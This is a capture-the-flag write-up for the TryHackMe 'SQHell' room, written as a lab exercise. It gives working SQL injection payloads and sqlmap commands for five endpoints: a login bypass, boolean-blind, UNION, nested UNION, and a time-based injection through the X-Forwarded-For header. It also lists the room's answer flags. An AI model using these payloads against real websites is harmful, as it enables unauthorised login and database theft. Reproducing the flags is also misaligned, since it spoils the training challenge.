# SQHell — TryHackMe

**Room:** [SQHell](https://tryhackme.com/room/sqhell)  
**Difficulty:** Easy  
**Status:** Done  
**Date:** 2026-12-22  
**Target:** `10.113.191.166`  
**Attacker tun0:** `192.168.132.73`

---

## Summary

Full chain: **5 SQL injection points** — `/login` (auth bypass), `/register/user-check` (boolean-based blind), `/post?id=` (UNION-based), `/user?id=` (nested UNION-based), `/terms-and-conditions` (`X-Forwarded-For` time-based blind) → extract all 5 flags from `flag` tables.

---

## 1. Enumeration

Gobuster:

```bash
gobuster dir -u http://10.113.191.166/ -w /usr/share/wordlists/dirb/common.txt
```

Found:
- `/login`
- `/register`
- `/user`
- `/post`
- `/terms-and-conditions` (found manually / larger wordlist)

---

## 2. Flag 1 — `/login` (Auth Bypass)

Classic SQL injection in the username field:

```bash
curl -s -X POST "http://10.113.191.166/login" --data "username=admin'-- -&password=x"
```

Payload `admin'-- -` comments out password check and logs in as admin. The flag is displayed on the page after login.

---

## 3. Flag 2 — `/register` (Boolean-Based Blind)

The register page checks username availability via AJAX:

```html
$.getJSON('/register/user-check?username='+ username, ...)
```

Endpoint: `http://10.113.191.166/register/user-check?username=test`

Confirm injection:

```bash
curl -s "http://10.113.191.166/register/user-check?username=test' AND '1'='1-- -"
curl -s "http://10.113.191.166/register/user-check?username=test' AND '1'='2-- -"
```

Responses differ (available vs taken). Extract flag via sqlmap:

```bash
sqlmap -u "http://10.113.191.166/register/user-check?username=test" --batch --technique=B --level=5 --risk=3 --sql-query="SELECT flag FROM flag"
```

---

## 4. Flag 3 — `/post?id=` (UNION-Based)

Union-based SQL injection with 4 columns. Confirm and extract:

```bash
sqlmap -u "http://10.113.191.166/post?id=1" --batch --level=5 --risk=3
sqlmap -u "http://10.113.191.166/post?id=1" --batch --technique=U --sql-query="SELECT flag FROM flag"
```

Or manually:

```bash
curl -s "http://10.113.191.166/post?id=-1 UNION SELECT 1,2,flag,4 FROM flag-- -"
```

---

## 5. Flag 4 — `/user?id=` (Nested UNION-Based)

The page uses a nested SQL query (subquery), so a direct UNION fails. Use a nested UNION payload:

```bash
curl -s "http://10.113.191.166/user?id=2 union all select \"1 union select 1,flag,3,4 from flag-- -\",1,2 from users#"
```

URL-encoded:

```
http://10.113.191.166/user?id=2%20union%20all%20select%20%221%20union%20select%201,flag,3,4%20from%20flag--%20-%22,1,2%20from%20users%23
```

The inner query extracts `flag` from the `flag` table and displays it on the page.

---

## 6. Flag 5 — `/terms-and-conditions` (`X-Forwarded-For` Time-Based Blind)

The page hints: *«We log your IP address for analytics purposes»*. The application trusts the `X-Forwarded-For` header and logs it in SQL.

Confirm time-based blind injection:

```bash
curl -s -w "\nTime: %{time_total}\n" -H "X-Forwarded-For: 1.2.3.4' AND SLEEP(5)-- -" http://10.113.191.166/terms-and-conditions
```

Extract via sqlmap:

```bash
sqlmap -u "http://10.113.191.166/terms-and-conditions" --headers="X-Forwarded-For: 1.2.3.4*" --batch --technique=T --level=5 --risk=3 --sql-query="SELECT flag FROM flag"
```

---

## Flags

| Point | Flag |
|---|---|
| `/login` | `THM{FLAG1:E786483E5A53075750F1FA792E823BD2}` |
| `/register/user-check` | `THM{FLAG2:C678ABFE1C01FCA19E03901CEDAB1D15}` |
| `/post?id=` | `THM{FLAG3:97AEB3B28A4864416718F3A5FAF8F308}` |
| `/user?id=` | `THM{FLAG4:BDF317B14EEF80A3F90729BF2B426BEF}` |
| `/terms-and-conditions` | 'THM{FLAG5:B9C690D3B914F7038BA1FC65B3FDF3C8}` |

![flag1](screenshots/Flag1.png)
![flag2](screenshots/Flag2.png)
![flag3](screenshots/Flag3.png)
![flag4](screenshots/Flag4.png)
![flag5](screenshots/Flag5.png)

---

## Key Takeaways

- `/login`: SQLi auth bypass with `-- -` comment.
- `/register/user-check`: boolean-based blind via AJAX username check.
- `/post?id=`: UNION-based with 4 columns.
- `/user?id=`: nested UNION (subquery) — wrap inner query in a string.
- `/terms-and-conditions`: time-based blind via `X-Forwarded-For` header.
- Each flag is stored in a `flag` table (except `/login`, which is displayed on the page).
